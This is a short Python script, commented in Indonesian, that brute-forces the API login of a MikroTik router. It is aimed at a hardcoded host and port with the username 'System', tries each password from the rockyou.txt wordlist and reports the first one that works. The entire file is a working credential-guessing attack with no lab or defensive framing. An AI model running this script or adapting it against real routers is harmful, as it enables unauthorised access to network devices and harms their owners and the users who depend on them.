from routeros_api import RouterOsApiPool
import sys

# Konfigurasi target
HOST = "id-53.hostddns.us"
PORT = 3088
USERNAME = "System"
WORDLIST = "rockyou.txt"

def check_connection(host, port, user, password):
    """Coba login sekali untuk cek apakah Mikrotik bisa diakses"""
    try:
        api_pool = RouterOsApiPool(host, username=user, password=password, port=port, plaintext_login=True)
        api_pool.disconnect()
        return True
    except Exception as e:
        return False

def brute_force():
    print(f"[INFO] Mengecek koneksi ke {HOST}:{PORT} ...")
    if not check_connection(HOST, PORT, "admin", "salah"):
        print("[ERROR] Tidak bisa terhubung ke Mikrotik. Pastikan IP/port benar dan API diaktifkan.")
        sys.exit(1)

    print(f"[INFO] Koneksi OK. Mulai brute force dengan user '{USERNAME}' ...")

    with open(WORDLIST, "r", encoding="latin-1") as f:
        for line in f:
            password = line.strip()
            try:
                api_pool = RouterOsApiPool(HOST, username=USERNAME, password=password, port=PORT, plaintext_login=True)
                api = api_pool.get_api()
                print(f"[SUCCESS] Password ditemukan: {password}")
                api_pool.disconnect()
                return
            except Exception:
                print(f"[FAILED] {USERNAME}:{password}")
                continue

    print("[INFO] Brute force selesai, tidak ada password yang cocok.")

if __name__ == "__main__":
    brute_force()
